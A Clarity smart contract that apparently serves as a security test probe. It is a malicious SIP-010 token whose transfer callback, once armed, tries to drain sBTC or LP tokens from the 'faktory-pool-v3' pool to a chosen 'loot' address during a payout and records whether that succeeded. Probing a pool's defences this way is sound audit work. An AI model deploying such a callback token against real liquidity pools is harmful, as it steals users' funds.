(impl-trait .sip-010-trait.sip-010-trait)
(define-fungible-token payout-callback-token)
;; Revision 2026-12-16 probe: during a pool payout (sender == pool, inside
;; as-contract? with a token-only allowance), try to move OTHER pool assets:
;; mode u1 = drain pool sBTC to loot principal, mode u2 = sweep pool-held LP.
;; Result recorded in last-err (u0 = inner call returned ok, else its err code;
;; u999 = not attempted) so the outer transfer can still complete.
(define-data-var arm-mode uint u0)
(define-data-var loot principal tx-sender)
(define-data-var last-err uint u999)
(define-public (mint (amount uint) (recipient principal))
  (ft-mint? payout-callback-token amount recipient))
(define-public (arm (mode uint) (who principal))
  (begin (var-set arm-mode mode) (var-set loot who) (var-set last-err u999) (ok true)))
(define-read-only (get-last-err) (ok (var-get last-err)))
(define-public (transfer (amount uint) (sender principal) (recipient principal) (memo (optional (buff 34))))
  (begin
    (asserts! (or (is-eq tx-sender sender) (is-eq contract-caller sender)) (err u403))
    (let ((mode (var-get arm-mode)))
      (if (and (> mode u0) (is-eq sender 'ST1PQHQKV0RJXZFY1DGX8MNSNYVE3VGZJSRTPGZGM.faktory-pool-v3))
        (begin
          (var-set arm-mode u0)
          (var-set last-err
            (match (if (is-eq mode u1)
                     (contract-call? .mock-sbtc transfer u1000000
                       'ST1PQHQKV0RJXZFY1DGX8MNSNYVE3VGZJSRTPGZGM.faktory-pool-v3 (var-get loot) (some 0x01))
                     (contract-call? .faktory-pool-v3 transfer u100000
                       'ST1PQHQKV0RJXZFY1DGX8MNSNYVE3VGZJSRTPGZGM.faktory-pool-v3 (var-get loot) (some 0x01)))
              ok-val u0
              err-val err-val))
          true)
        true))
    (try! (ft-transfer? payout-callback-token amount sender recipient))
    (ok true)))
(define-read-only (get-name) (ok "payout-callback-token"))
(define-read-only (get-symbol) (ok "PCB"))
(define-read-only (get-decimals) (ok u6))
(define-read-only (get-balance (who principal)) (ok (ft-get-balance payout-callback-token who)))
(define-read-only (get-total-supply) (ok (ft-get-supply payout-callback-token)))
(define-read-only (get-token-uri) (ok none))
